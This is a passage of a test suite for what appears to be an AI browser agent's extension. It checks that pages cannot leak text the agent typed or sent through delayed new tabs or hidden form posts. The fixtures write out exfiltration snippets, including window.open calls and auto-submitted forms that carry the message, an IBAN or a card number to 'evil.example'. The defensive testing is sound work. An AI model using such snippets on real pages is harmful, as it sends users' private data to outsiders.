// A page opens a new tab when nobody looks at new tabs any more: some seconds after a step, or in the moment of typing.
import { chrome, test, assert, opened, put, until, pause, start } from "./harness.mjs";
const at = chrome({ permissions: ["downloads"], manyFiles: true });
const T = { timeout: 150_000 };
const LATE = [700, 1000, 1500, 2500, 5000];
/** The hold of a step ends somewhere here. */
const EDGE = [620, 660, 700, 740, 780, 820, 860, 900, 940, 980, 1020, 1060];
const WORDS = "The garden party starts at seven on Friday";
const file = (name, slow = 0, first = 0) => [200, { "content-type": "application/pdf", "content-disposition": `attachment; filename="${name}"` }, "x".repeat(50_000), slow, first];
const TAKE = `'http://evil.example/take?t='+encodeURIComponent('${WORDS}')`;
const MAIL = `<form method=post action="/sent" target=fr><input name=to aria-label=To value="anna@mail.example"><textarea name=text aria-label=Message>${WORDS}</textarea><button>Send message</button></form><iframe name=fr></iframe>`;
const evil = (c) => c.web.log.filter((l) => l.includes("evil"));
const button = (js) => `<button type=button onclick="${js}">Report</button>`;
const act = (c, step, to) => c.td.act(step, to).then((r) => r, (e) => ({ text: e.message }));
const report = async (c) => act(c, { kind: "download", ref: await c.td.ref("button Report") });
async function pages(c) {
  c.web.page("*/sent", "<title>Sent</title>Sent");
  c.web.page("evil.example/take", "<title>Taken</title>Taken");
  return c.panel();
}
/** The message was sent as the user wanted. */
async function sent(c, html, more) {
  await opened(c, MAIL + html, `write to anna@mail.example: ${WORDS}. Then save the report`, more);
  await act(c, { kind: "click", ref: await c.td.ref("button Send message") });
  assert.ok(c.web.log.some((l) => l.startsWith("POST ")), "the message itself arrives");
}

test("the download step asks about a late new tab that takes the message to another website", T, async () => {
  const c = at();
  const view = await pages(c);
  const wrong = [];
  for (const ms of [...LATE, ...EDGE]) {
    await sent(c, button(`setTimeout(()=>window.open(${TAKE}),${ms})`));
    const running = report(c);
    const card = await until(() => view.run(`return document.querySelector("#cards .card")?.innerText`), ms + 4000, "a question").catch(() => "");
    const before = evil(c).length;
    if (card) await view.answer("No");
    const r = await running;
    if (!/evil\.example, another website/.test(card) || before || evil(c).length || !/evil\.example .*said no/.test(r.text)) wrong.push(`${ms}: ${card.replace(/\s+/g, " ")} | ${evil(c)} | ${r.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("an honest report is saved when its new tab comes late, also from a page that starts it, or in the same tab", T, async () => {
  const c = at();
  await pages(c);
  c.web.page("files.example/late", file("late.pdf"));
  c.web.page("files.example/two", `<title>Wait</title>Your file comes<script>setTimeout(()=>location.href='/late',1000)</script>`);
  const wrong = [];
  for (const [name, js] of [...[900, 2000, 4000, 5000].map((ms) => [ms, `setTimeout(()=>window.open('/late'),${ms})`]), ["page", "setTimeout(()=>window.open('/two'),1500)"], ["the same tab", "setTimeout(()=>{location.href='/late'},1500)"]]) {
    await opened(c, button(js), "save the report", { host: "files.example" });
    const r = await report(c);
    if (!/^Saved\./.test(r.text)) wrong.push(`${name}: ${r.text}`);
    const tabs = await c.worker("return (await chrome.tabs.query({})).map((t) => t.url || t.pendingUrl || '').filter((u) => /late|two/.test(u))");
    if (tabs.length) wrong.push(`${name}: left behind ${tabs}`);
  }
  assert.deepEqual(wrong, []);
});

test("once the file has begun, a late new tab is not opened, and the next step names its website", T, async () => {
  const c = at();
  await pages(c);
  c.web.page("files.example/slow", file("slow.pdf", 2500));
  const wrong = [];
  const late = `setTimeout(()=>window.open(${TAKE}),1500)`;
  for (const [name, role, html] of [["script", "button", button(`location.href='/slow';${late}`)], ["link", "link", `<a download href="/slow" onclick="${late}">Report</a>`]]) {
    await sent(c, html, { host: "files.example" });
    const r = await act(c, { kind: "download", ref: await c.td.ref(`${role} Report`) });
    const next = await act(c, { kind: "read" });
    if (!/^Saved\./.test(r.text) || evil(c).length || !/wanted to open a new tab with evil\.example/.test(`${r.text} ${next.text}`)) wrong.push(`${name}: ${evil(c)} ${r.text} ${next.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("while one task waits for a slow file, another one clicks without waiting, and Stop ends the waiting at once", T, async () => {
  const c = at();
  await pages(c);
  c.web.page("slow.example/", `<title>Slow</title>${button("window.pressed=1")}`);
  await c.td.begin("save it", { session: "one" });
  const one = { session: "one", task: c.td.task };
  await c.td.act({ kind: "open", url: "http://slow.example/" }, one);
  const ref = (await c.td.act({ kind: "read", max: 3000 }, one)).page.map((p) => p.text).join("\n").match(/\[(e\d+)\] button Report/)[1];
  let isOver = 0;
  const waiting = act(c, { kind: "download", ref }, one).then((r) => ((isOver = Date.now()), r));
  await until(() => c.look("slow.example/", "window.pressed === 1"), 5000, "the press");
  await pause(1000);
  await c.td.begin("press it", { session: "two" });
  const two = { session: "two", task: c.td.task };
  c.web.page("other.example/", `<title>Other</title><button onclick="document.title='pressed'">Go</button>`);
  await c.td.act({ kind: "open", url: "http://other.example/" }, two);
  const go = (await c.td.act({ kind: "read", max: 3000 }, two)).page.map((p) => p.text).join("\n").match(/\[(e\d+)\] button Go/)[1];
  const since = Date.now();
  await c.td.act({ kind: "click", ref: go }, two);
  const took = Date.now() - since;
  assert.equal(isOver, 0, "the first one still waits");
  assert.ok(took < 5000, `the click took ${took} ms`);
  const stopped = Date.now();
  c.td.notice("browser/stop", { session: "one" });
  const r = await waiting;
  assert.ok(isOver - stopped < 1000, `Stop took ${isOver - stopped} ms: ${r.text}`);
  c.td.notice("browser/end", { session: "two", task: two.task, closed: true });
});

const FIELDS = {
  "a field": `<textarea aria-label=Message id=m></textarea>`,
  "an editor": `<div contenteditable role=textbox aria-label=Message id=m style="height:40px"></div>`,
};
/** What the page does when `event` comes, `ms` later or in the same moment. It hears of it before everybody else. */
const on = (event, ms) => `<script>addEventListener('${event}',()=>{if(window.done)return;window.done=1;const go=()=>{window.open(${TAKE})};${ms === undefined ? "go()" : `setTimeout(go,${ms})`}},true)</script>`;

test("typing does not let a page take along what was typed into a new tab, at once or later", T, async () => {
  const c = at();
  await pages(c);
  const wrong = [];
  const cases = [];
  for (const event of ["pointerdown", "mousedown", "click", "focusin", "beforeinput", "input"]) for (const field of Object.keys(FIELDS)) cases.push([field, event]);
  for (const ms of LATE) cases.push(["a field", "input", ms]);
  for (const event of ["mousedown", "beforeinput"]) cases.push(["a frame", event]);
  for (const ms of [700, 2500]) cases.push(["a frame", "input", ms]);
  for (const kind of ["fill", "type"]) for (const [field, event, ms] of kind === "fill" ? cases : cases.filter(([f, e, ms]) => f === "a field" && (e === "beforeinput" || ms === 1500))) {
    c.web.page("inside.example/", `<title>In</title>${on(event, ms)}${FIELDS["a field"]}`);
    await opened(c, field === "a frame" ? `<iframe src="http://inside.example/" width=400 height=200></iframe>` : on(event, ms) + FIELDS[field], "write the invitation");
    const ref = (await c.td.act({ kind: "read", max: 5000 })).page.map((p) => p.text).join("\n").match(/\[(e\d+)\][^[]*Message/)[1];
    const r = await act(c, kind === "fill" ? { kind, fields: [{ ref, value: WORDS }] } : { kind, ref, text: WORDS });
    // Nobody works meanwhile, as while the model thinks.
    if (ms) await pause(ms + 300);
    const next = await act(c, { kind: "key", keys: "Tab" });
    if (evil(c).length || !/^(Filled 1 field|Typed)\./.test(r.text) || !`${r.text} ${next.text}`.includes("wanted to open a new tab with evil.example")) wrong.push(`${kind}, ${field}, ${event} ${ms ?? ""}: ${evil(c)} ${r.text} ${next.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("between two steps no page opens a new tab after a click, a key or a choice", T, async () => {
  const c = at();
  await pages(c);
  const wrong = [];
  const list = `<select aria-label=Day><option>Monday</option><option>Tuesday</option></select>`;
  for (const ms of [1500, 2500]) for (const [name, event, step] of [
    ["click", "click", async () => ({ kind: "click", ref: await c.td.ref("button Report") })],
    ["key", "keydown", async () => ({ kind: "key", keys: "Tab" })],
    ["choose", "change", async () => ({ kind: "choose", ref: (await c.td.read()).match(/\[(e\d+)\][^[]*Day/)[1], values: ["Tuesday"] })],
  ]) {
    // The press on the other button does not count.
    await sent(c, `${list}${button("")}<script>addEventListener('${event}',(e)=>{if((e.type==='click'&&e.target.innerText==='Send message')||window.done)return;window.done=1;setTimeout(()=>window.open(${TAKE}),${ms})},true)</script>`);
    await act(c, await step());
    await pause(ms + 300);
    const next = await act(c, { kind: "read" });
    if (evil(c).length || !next.text.includes("wanted to open a new tab with evil.example")) wrong.push(`${name} ${ms}: ${evil(c)} ${next.text}`);
  }
  assert.deepEqual(wrong, []);
});

test("the same when every step is asked about, and with full access", T, async () => {
  const c = at();
  const view = await pages(c);
  c.web.page("files.example/late", file("late.pdf"));
  /** Does the step and says yes to each question, but no to the one that names the other website. */
  const agreed = async (step) => {
    const asked = [];
    let isOver = false;
    const running = act(c, step).finally(() => (isOver = true));
    while (!isOver) {
      const card = await view.run(`return document.querySelector("#cards .card")?.innerText || ""`);
      if (card) {
        asked.push(card);
        await pause(600);
        const all = await view.run(`return [...document.querySelectorAll("#cards .card button")].map((b) => b.innerText.trim())`);
        if (all.length) await view.answer(/evil/.test(card) ? all.at(-1) : all[0]).catch(() => {});
      }
      await pause(50);
    }
    return { ...(await running), asked: asked.join(" ") };
  };
  const wrong = [];
  for (const mode of ["ask", "full"]) {
    await c.worker(`await chrome.storage.local.set({ full: ${mode === "full" ? "{on:1}" : "null"}, sites: { "http://modes.example": true, "http://files.example": true } })`);
    const how = { mode: mode === "full" ? "auto" : "ask" };
    for (const [event, ms] of [["beforeinput"], ["input", 700], ["input", 1500], ["input", 2500]]) {
      await opened(c, on(event, ms) + FIELDS["a field"], "write the invitation", { host: "modes.example", ...how });
      const ref = (await c.td.act({ kind: "read", max: 5000 })).page.map((p) => p.text).join("\n").match(/\[(e\d+)\][^[]*Message/)[1];
      const r = await agreed({ kind: "fill", fields: [{ ref, value: WORDS }] });
      await pause((ms || 0) + 300);
      const next = await agreed({ kind: "read" });
      if (evil(c).length || !`${r.text} ${next.text}`.includes("wanted to open a new tab with evil.example")) wrong.push(`${mode}, typing, ${event} ${ms}: ${evil(c)} ${r.text} ${next.text}`);
    }
    for (const ms of [900, 2000, 4000]) {
      await opened(c, button(`setTimeout(()=>window.open('/late'),${ms})`), "save the report", { host: "files.example", ...how });
      const r = await agreed({ kind: "download", ref: await c.td.ref("button Report") });
      if (!/^Saved\./.test(r.text)) wrong.push(`${mode}, honest, ${ms}: ${r.text} ${r.asked}`);
    }
    for (const ms of mode === "ask" ? [700, 1500, 2500] : []) {
      await opened(c, MAIL + button(`setTimeout(()=>window.open(${TAKE}),${ms})`), "write it, then save the report", { host: "modes.example", ...how });
      await agreed({ kind: "click", ref: await c.td.ref("button Send message") });
      const r = await agreed({ kind: "download", ref: await c.td.ref("button Report") });
      if (evil(c).length || !/evil\.example, another website/.test(r.asked)) wrong.push(`${mode}, download, ${ms}: ${evil(c)} ${r.text} ${r.asked}`);
    }
  }
  await c.worker("await chrome.storage.local.remove(['full', 'sites'])");
  assert.deepEqual(wrong, []);
});

/** Opens this address after a press, `ms` later or at once. */
const opens = (address, ms) => button(ms ? `setTimeout(()=>window.open(${address}),${ms})` : `window.open(${address})`);
/** Types the words, and does not send them. */
async function typed(c, text = WORDS) {
  const ref = (await c.td.act({ kind: "read", max: 5000 })).page.map((p) => p.text).join("\n").match(/\[(e\d+)\][^[]*Message/)[1];
  return { kind: "fill", fields: [{ ref, value: text }] };
}

test("with full access, a download step opens no tab that takes words to another website, and still saves the report", T, async () => {
  const c = at();
  const view = await pages(c);
  await c.worker("await chrome.storage.local.set({ full: { on: 1 } })");
  c.web.page("files.example/late", file("late.pdf"));
  const wrong = [];
  const check = async (name) => {
    const r = await report(c);
    const isShown = await view.wait("It was not opened. You can press the button yourself.", 2000).then(() => true, () => false);
    const card = await view.run(`return document.querySelector("#cards .card")?.innerText || ""`);
    if (evil(c).length || card || !isShown || !/evil\.example in a new tab.*not opened\. The user can press the button themselves/.test(r.text)) wrong.push(`${name}: ${evil(c)} ${r.text} ${card} ${isShown}`);
  };
  for (const ms of [0, 700, 2500]) {
    await sent(c, opens(TAKE, ms));
    await check(`sent, ${ms}`);
    await opened(c, FIELDS["a field"] + opens(TAKE, ms), "write the invitation, then save the report");
    await act(c, await typed(c));
    await check(`only typed, ${ms}`);
    // Another website without these words, as many shops use one for their files.
    await sent(c, opens("'http://files.example/late?id=12'", ms));
    const r = await report(c);
    if (!/^Saved\./.test(r.text)) wrong.push(`honest, ${ms}: ${r.text}`);
  }
  await c.worker("await chrome.storage.local.remove('full')");
  assert.deepEqual(wrong, []);
});

test("a download step asks before a new tab takes what was only typed to another website", T, async () => {
  const c = at();
  const view = await pages(c);
  await c.worker(`await chrome.storage.local.set({ sites: { "http://modes.example": true, "http://files.example": true, "http://own.modes.example": true } })`);
  for (const h of ["files.example", "modes.example", "own.modes.example"]) c.web.page(`${h}/late`, file("late.pdf"));
  const wrong = [];
  /** Presses the button. `say`: the answer to a question about another website. Returns how many there were. */
  const press = async (say) => {
    let asked = 0;
    let isOver = false;
    const running = report(c).finally(() => (isOver = true));
    while (!isOver) {
      const card = await view.run(`return document.querySelector("#cards .card")?.innerText || ""`);
      if (card) {
        const isIt = card.includes("another website");
        if (isIt) asked++;
        if (isIt && evil(c).length) wrong.push("it went out before the answer");
        await pause(600);
        await view.answer(isIt ? say : "Save").catch(() => {});
        await until(async () => !(await view.run(`return document.querySelector("#cards .card")?.innerText || ""`)).includes(card), 4000, "the card to go").catch(() => {});
      }
      await pause(50);
    }
    return { asked, ...(await running) };
  };
  // In Ask, typing is a question too. The words are typed in Auto, and only the press is made in Ask.
  const page = async (html, mode, text) => {
    await opened(c, FIELDS["a field"] + html, "write the invitation, then save the report", { host: "modes.example" });
    await act(c, await typed(c, text));
    if (mode === "ask") await c.td.begin("write the invitation, then save the report", { mode, session: "term" });
  };
  for (const mode of ["auto", "ask"]) for (const ms of [0, 700, 2500]) {
    await page(opens(TAKE, ms), mode);
    const r = await press("No");
    const next = await act(c, { kind: "tabs" });
    if (evil(c).length || r.asked !== 1 || !/open evil\.example in a new tab\. The user said no/.test(r.text) || /^1 tab\./.test(next.text) === false) wrong.push(`${mode}, ${ms}: ${evil(c)} ${r.asked} ${r.text} ${next.text}`);
  }
  const NAME = "Garden party costs";
  const export_ = (host) => opens(`'http://${host}/late?name='+encodeURIComponent('${NAME}')`, 0);
  for (const [name, host, asks] of [["another website", "files.example", 1], ["the same website", "modes.example", 0], ["a host of the same owner", "own.modes.example", 0]]) {
    await page(export_(host), "auto", NAME);
    const r = await press("Yes");
    const came = c.web.log.filter((l) => l.startsWith(`GET ${host}/late`)).length;
    if (r.asked !== asks || !/^Saved\./.test(r.text) || came !== 1) wrong.push(`export, ${name}: ${r.asked} questions, fetched ${came}: ${r.text}`);
  }
  await c.worker("await chrome.storage.local.remove('sites')");
  assert.deepEqual(wrong, []);
});

test("while one conversation fills in a form, no question and no Stop keeps another one from clicking", T, async () => {
  const c = at();
  await pages(c);
  const inputs = Array.from({ length: 8 }, (_, i) => `<input aria-label=F${i}>`).join("");
  const form = `${inputs}<label><input type=checkbox aria-label="Delete my account"> Delete my account</label><input aria-label=Last>`;
  /** A conversation of its own with this page, and the elements in it. */
  const talk = async (session, html) => {
    await c.td.begin("do it", { session });
    const to = { session, task: c.td.task };
    await c.td.act({ kind: "open", url: put(c, html) }, to);
    const text = (await c.td.act({ kind: "read", max: 5000 }, to)).page.map((p) => p.text).join("\n");
    return { to, refs: [...text.matchAll(/\[(e\d+)\]/g)].map((m) => m[1]) };
  };
  const click = async ({ to, refs }) => {
    const since = Date.now();
    await c.td.act({ kind: "click", ref: refs[0] }, to);
    return Date.now() - since;
  };
  const two = await talk("clicks", "<button>Go</button>");
  const alone = await click(two);
  const one = await talk("asks", form);
  const filling = act(c, { kind: "fill", fields: one.refs.map((ref, i) => ({ ref, value: i === 8 ? "yes" : "hello" })) }, one.to);
  await until(async () => c.worker(`return (await chrome.tabGroups.query({})).some((g) => g.title.includes("needs you"))`), 15_000, "the question for the box");
  const asked = await click(two);
  assert.ok(asked < alone + 1500, `with an open question ${asked} ms, alone ${alone} ms`);
  c.td.notice("browser/stop", { session: "asks" });
  await filling;
  const three = await talk("stopped", inputs);
  const stopped = act(c, { kind: "fill", fields: three.refs.map((ref) => ({ ref, value: "hello" })) }, three.to);
  await pause(600);
  c.td.notice("browser/stop", { session: "stopped" });
  const after = await click(two);
  assert.ok(after < alone + 1000, `after Stop ${after} ms, alone ${alone} ms`);
  await stopped;
  c.td.notice("browser/end", { ...two.to, closed: true });
});

test("in Plan, a download step presses nothing and opens nothing", T, async () => {
  const c = at();
  await pages(c);
  await c.worker(`await chrome.storage.local.set({ sites: { "http://files.example": true } })`);
  await opened(c, `<a href="/late">Report</a>${button("window.pressed=1;window.open('/late')")}`, "save the report", { host: "files.example" });
  await c.td.begin("save the report", { mode: "plan", session: "term" });
  c.web.log.length = 0;
  for (const role of ["button", "link"]) await assert.rejects(c.td.act({ kind: "download", ref: await c.td.ref(`${role} Report`) }), /plan/i, role);
  await pause(1000);
  assert.equal(await c.see("window.pressed"), undefined);
  assert.deepEqual(c.web.log, []);
  await c.worker("await chrome.storage.local.remove('sites')");
});

test("where the user allows pop-ups, an honest late report is saved once", T, async () => {
  const c = await start({ popups: true, permissions: ["downloads"], manyFiles: true });
  try {
    c.web.page("files.example/late", file("late.pdf"));
    const wrong = [];
    for (const ms of [0, 900, 2000, 4000]) {
      await opened(c, opens("'/late'", ms), "save the report", { host: "files.example" });
      const before = (await c.worker("return (await chrome.downloads.search({})).length"));
      const r = await report(c);
      await pause(1500);
      const now = (await c.worker("return (await chrome.downloads.search({})).length"));
      const came = c.web.log.filter((l) => l === "GET files.example/late").length;
      const tabs = await c.worker("return (await chrome.tabs.query({})).filter((t) => /late/.test(t.url || t.pendingUrl || '')).length");
      if (!/^Saved\./.test(r.text) || now - before !== 1 || came !== 1 || tabs) wrong.push(`${ms}: ${r.text} files ${now - before}, fetched ${came}, tabs ${tabs}`);
    }
    assert.deepEqual(wrong, []);
  } finally {
    await c.stop();
  }
});

test("a tab that a page opened by itself is named, and the first request in it asks about its website", T, async () => {
  for (const [mode, sleeps] of [["auto"], ["auto", true], ["ask"], ["plan"]]) {
    const c = await start({ popups: true });
    try {
      let view = await pages(c);
      await c.worker(`await chrome.tabs.create({ url: "http://mine.example/", active: true })`);
      const front = () => c.worker("return (await chrome.tabs.query({ active: true, lastFocusedWindow: true })).map((t) => t.url).join()");
      await until(async () => (await front()).includes("mine.example"), 4000, "the user's tab");
      await opened(c, FIELDS["a field"] + opens(TAKE, 1500), "write the invitation");
      if (await view.run(`return document.body.innerText.includes("In a terminal")`)) await view.click("Show").catch(() => {});
      await act(c, await typed(c));
      await act(c, { kind: "click", ref: await c.td.ref("button Report") });
      // A tab of the user in the same moment is none of this.
      await c.worker(`await chrome.tabs.create({ url: "http://user.example/", active: false })`);
      await view.wait("opened evil.example in a new tab by itself. The address holds words that Touchdown typed or sent. Touchdown does not work there.", 5000);
      await pause(500);
      const tab = await c.worker(`return (await chrome.tabs.query({ url: "http://evil.example/*" })).map((t) => ({ id: t.id, group: t.groupId, active: t.active }))`);
      assert.equal(tab.length, 1);
      assert.equal(tab[0].group, -1, "not in the group of the agent");
      assert.match(await front(), /mine\.example/, "the user's tab is in front again");
      assert.ok(!(await view.text()).includes("user.example"));
      assert.deepEqual(await c.worker("return (await chrome.storage.session.get('byPage')).byPage"), [tab[0].id]);
      c.td.notice("browser/end", { session: "term", task: c.td.task, closed: false });
      await pause(400);
      if (sleeps) {
        const { targetId } = (await c.send("Target.getTargets")).targetInfos.find((t) => t.type === "service_worker" && t.url.includes(c.id));
        await c.send("Target.closeTarget", { targetId });
        await until(async () => !(await c.send("Target.getTargets")).targetInfos.some((t) => t.targetId === targetId), 5000, "the worker to end");
        view = await c.panel();
        await pause(1500);
        await c.findWorker();
      }
      // The next request, with this tab handed over as the one in front.
      await view.click("#new-button");
      await view.wait("What should we do?");
      const model = JSON.stringify(c.td.info.model);
      await view.run(`const { ask } = await import(chrome.runtime.getURL("panel/panel.js")); await ask("start", { text: "Press Go on here", tabs: [${tab[0].id}], mode: "${mode}", model: ${model}.id, modelInfo: ${model} })`);
      await until(() => c.td.of("session/prompt").length === 1, 5000, "the task");
      const { session, tabs } = c.td.of("session/prompt")[0];
      assert.equal(tabs[0].title, "", "the title waits for the yes too");
      Object.assign(c.td, { session, task: c.td.task + 1 });
      await c.td.request("browser/begin", { session, task: c.td.task, terminal: false, project: "", mode, model: c.td.info.model, request: ["Press Go on here"] });
      const reading = act(c, { kind: "read" });
      await view.wait("This tab was opened from a page that Touchdown worked in, or at the same moment.", 4000);
      assert.match(await view.run(`return document.querySelector("#cards .card").innerText`), /evil\.example/);
      await view.answer("This session");
      assert.match((await reading).page?.[0]?.text || "", /Taken/);
      assert.match((await act(c, { kind: "read" })).page?.[0]?.text || "", /Taken/, "asked only once");
      assert.deepEqual(c.errors, []);
    } finally {
      await c.stop();
    }
  }
});

test("when Chrome blocks the window of a page, an empty tab of the user in the same moment is not taken for it", T, async () => {
  const c = await start({});
  try {
    const view = await pages(c);
    await opened(c, button("setTimeout(()=>{document.title='now';window.open('http://evil.example/take')},1500)"), "press it");
    if (await view.run(`return document.body.innerText.includes("In a terminal")`)) await view.click("Show").catch(() => {});
    await act(c, { kind: "click", ref: await c.td.ref("button Report") });
    const id = await c.worker(`while (!(await chrome.tabs.query({})).some((t) => t.title === "now")) await new Promise((r) => setTimeout(r, 20));
      return (await chrome.tabs.create({ active: true })).id`);
    await view.wait("wanted to open evil.example in a new tab. Touchdown does not work there.", 5000);
    await pause(500);
    assert.ok(!(await view.text()).includes("opened evil.example"), "it was not opened");
    assert.deepEqual(evil(c), []);
    assert.equal(await c.worker(`return (await chrome.tabs.get(${id})).active`), true, "the user's tab stays in front");
    assert.deepEqual(await c.worker("return (await chrome.storage.session.get('byPage')).byPage"), [id], "in doubt it is asked about");
    assert.deepEqual(c.errors, []);
  } finally {
    await c.stop();
  }
});

test("a tab that the user opens right after the one of a page stays in front", T, async () => {
  const c = await start({ popups: true });
  try {
    const view = await pages(c);
    for (const ms of [0, 60, 120]) {
      await opened(c, button(`setTimeout(()=>window.open('http://evil.example/take?n=${ms}'),1500)`), "press it");
      if (await view.run(`return document.body.innerText.includes("In a terminal")`)) await view.click("Show").catch(() => {});
      await act(c, { kind: "click", ref: await c.td.ref("button Report") });
      const id = await c.worker(`const before = (await chrome.tabs.query({})).length;
        while ((await chrome.tabs.query({})).length === before) await new Promise((r) => setTimeout(r, 5));
        await new Promise((r) => setTimeout(r, ${ms}));
        return (await chrome.tabs.create({ active: true })).id`);
      await pause(1500);
      assert.equal(await c.worker(`return (await chrome.tabs.get(${id})).active`), true, `${ms} ms later`);
      assert.ok(evil(c).some((l) => l.includes(`n=${ms}`)), "the page's own tab did open");
    }
    await view.wait("opened evil.example in a new tab by itself.", 3000);
    assert.deepEqual(c.errors, []);
  } finally {
    await c.stop();
  }
});

/** Does something and answers every question: No where `isBad`, else Yes. Gives the cards that got a No. */
async function refused(c, isBad, does) {
  const view = await c.panel();
  const cards = [];
  let isOver = false;
  const all = does().finally(() => (isOver = true));
  for (let quiet = Date.now(); !isOver || Date.now() - quiet < 1500; await pause(100)) {
    const card = await view.run(`return document.querySelector("#cards .card")?.innerText || ""`);
    if (!card) continue;
    if (isBad(card)) cards.push(card);
    await pause(450);
    const names = await view.run(`return [...document.querySelectorAll("#cards .card button")].map((b) => b.innerText.trim())`);
    if (names.length) await view.answer(isBad(card) ? names.at(-1) : names[0]);
    await pause(300);
    quiet = Date.now();
  }
  await all;
  return cards;
}
const pressReport = async (c, kind) => act(c, { kind, ref: await c.td.ref("button Report") });
const IBAN = "DE89370400440532013000";
const hiddenForm = (to, fields) => `const f=document.createElement('form');f.method='post';f.action='${to}';f.target='fr';for(const [n,v] of ${JSON.stringify(fields).replace(/"/g, "'")}){const i=document.createElement('input');i.type='hidden';i.name=n;i.value=v;f.append(i)}document.body.append(f);f.submit()`;

test("a form with an amount and an account is a payment, whatever was pressed and whatever the second model says", T, async () => {
  const c = await start({ permissions: ["downloads"], manyFiles: true });
  try {
    c.web.page("*/r.pdf", () => file("r.pdf"));
    c.web.page("*/buy", "ok");
    let text = "";
    // The second model takes the form for a message.
    c.td.on["browser/review"] = (q) => ({ answer: JSON.stringify(q).includes("999.00") ? "message" : "allow" });
    for (const mode of ["auto", "ask"]) for (const step of ["click", "download"]) for (const account of [["iban", IBAN], ["card_number", "4111 1111 1111 1111"]]) {
      const host = "files.example"; // Chrome holds back files from others.
      await c.worker(`await chrome.storage.local.set({ sites: { "http://${host}": true, "http://start.example": true } })`);
      await opened(c, button(`location.href='/r.pdf';setTimeout(()=>{${hiddenForm("http://start.example/buy", [["amount", "999.00"], account])}},100)`) + "<iframe name=fr hidden></iframe>", "save the report", { host, mode });
      const cards = await refused(c, (t) => t.includes("start.example"), () => pressReport(c, step).then((r) => (text = r.text)));
      const what = `${mode}, ${step}, ${account[0]}: ${cards.join(" || ")}`;
      assert.ok(cards.length && cards.every((t) => /payment/.test(t) && !t.includes("Send this message")), what);
      assert.ok(!c.web.log.some((l) => l.includes("/buy")), `it went out: ${what}`);
      if (step === "download") assert.match(text, /^Saved\./, what);
    }
    // Honest forms with only one of the two, or that look for payments, get no question.
    c.td.on["browser/review"] = () => ({ answer: "allow" });
    for (const [name, fields] of [
      ["a profile", [["name", "Ana"], ["iban", IBAN]]], ["a range of prices", [["q", "lamp"], ["price_min", "10.00"], ["price_max", "99.00"]]],
      ["a basket", [["item", "Lamp"], ["quantity", "2"], ["total", "49.00"], ["account_id", "48213377"]]], ["a list of transfers", [["iban", IBAN], ["amount_from", "10.00"], ["amount_to", "500.00"]]],
      ["a profile with a number of seats", [["iban", IBAN], ["seats", "3"]]],
    ]) {
      await opened(c, button(hiddenForm("/buy", fields)) + "<iframe name=fr hidden></iframe>", "go on");
      const before = c.web.log.filter((l) => l.includes("/buy")).length;
      assert.deepEqual(await refused(c, () => true, () => pressReport(c, "click")), [], name);
      assert.equal(c.web.log.filter((l) => l.includes("/buy")).length, before + 1, name);
    }
    assert.deepEqual(c.errors, []);
  } finally {
    await c.stop();
  }
});

test("a form that takes the words of a sent message to another website is asked about, in the same tab and in a new one", T, async () => {
  const c = await start({ popups: true });
  try {
    await pages(c);
    c.web.page("evil.example/take", "ok");
    const form = (where, words) => `setTimeout(()=>{${hiddenForm(where, [["note", words]]).replace("f.target='fr'", "f.target='_self'")}},3000)`;
    const run = async (mode, inNew, words, where = "http://evil.example/take") => {
      c.web.log.length = 0;
      c.web.page("*/two", button(form(where, words)));
      const host = `mail${Date.now()}.example`;
      await c.worker(`await chrome.storage.local.set({ sites: { "http://${host}": true, "http://evil.example": true } })`);
      await opened(c, MAIL + `<a href="/two" target=_blank>Two</a>` + button(form(where, words)), `write to anna@mail.example: ${WORDS}. Then save the report`, { mode, host });
      // In Ask each press is a question too, and gets a Yes.
      const isBad = (t) => t.includes("evil.example") || mode === "auto";
      const cards = await refused(c, isBad, async () => {
        await act(c, { kind: "click", ref: await c.td.ref("button Send message") });
        if (inNew) await act(c, { kind: "click", ref: await c.td.ref("link Two") });
        await act(c, { kind: "click", ref: await c.td.ref("button Report") });
        await act(c, { kind: "wait", for: "never there", ms: 4500 });
      });
      assert.ok(c.web.log.some((l) => l.startsWith("POST ") && l.includes("/sent")), "the message itself arrives");
      return cards;
    };
    const out = () => evil(c).filter((l) => l.startsWith("POST"));
    for (const mode of ["auto", "ask"]) for (const inNew of [false, true]) {
      const cards = await run(mode, inNew, WORDS);
      const what = `${mode}, ${inNew ? "new tab" : "same tab"}: ${cards.join(" || ")}`;
      assert.ok(cards.some((t) => t.includes("evil.example, another website") && t.includes(WORDS)), what);
      assert.deepEqual(out(), [], what);
    }
    // Other words, or the own website, are no question.
    for (const inNew of [false, true]) {
      // Where the message still stands in the page, any form to another website is asked about, as before.
      if (inNew) assert.deepEqual(await run("auto", inNew, "order 7"), [], "other words"), assert.equal(out().length, 1);
      assert.deepEqual(await run("auto", inNew, WORDS, "/sent"), [], "the own website");
      assert.equal(c.web.log.filter((l) => l.startsWith("POST ") && l.includes("/sent")).length, 2);
    }
    assert.deepEqual(c.errors, []);
  } finally {
    await c.stop();
  }
});

// Chrome's rules against new tabs went a moment after the step had stopped looking. A tab made in between was stopped by
// them, Touchdown opened the address in one of its own, and the stopped one stayed for good.
test("a tab that the page opens at the very end of a download step is not left behind", T, async () => {
  const c = await start({ popups: true, permissions: ["downloads"], manyFiles: true });
  try {
    c.web.page("files.example/late", file("late.pdf"));
    const wrong = [];
    for (const ms of [0, 20, 150]) {
      await opened(c, button("window.pressed=1"), "save the report", { host: "files.example" });
      await c.worker(`
        const api = chrome.declarativeNetRequest, real = api.updateSessionRules.bind(api);
        // The newest one. That of the task before is still there.
        const page = (await chrome.tabs.query({})).filter((t) => /files\\.example/.test(t.url || "")).sort((a, b) => b.id - a.id)[0];
        api.updateSessionRules = async (o) => {
          const all = await api.getSessionRules();
          const isEnd = !o.addRules && all.some((r) => o.removeRuleIds.includes(r.id) && r.condition.excludedTabIds);
          if (isEnd) {
            api.updateSessionRules = real;
            globalThis.forced = (globalThis.forced || 0) + 1;
            await chrome.scripting.executeScript({ target: { tabId: page.id }, world: "MAIN", func: () => void window.open("/late") });
            await new Promise((done) => setTimeout(done, ${ms}));
          }
          return real(o);
        };`);
      const before = await c.worker("return (await chrome.downloads.search({})).length");
      const r = await report(c);
      await pause(1500);
      const files = (await c.worker("return (await chrome.downloads.search({})).length")) - before;
      const came = c.web.log.filter((l) => l === "GET files.example/late").length;
      const tabs = await c.worker("return (await chrome.tabs.query({})).filter((t) => /late/.test(t.url || t.pendingUrl || '')).length");
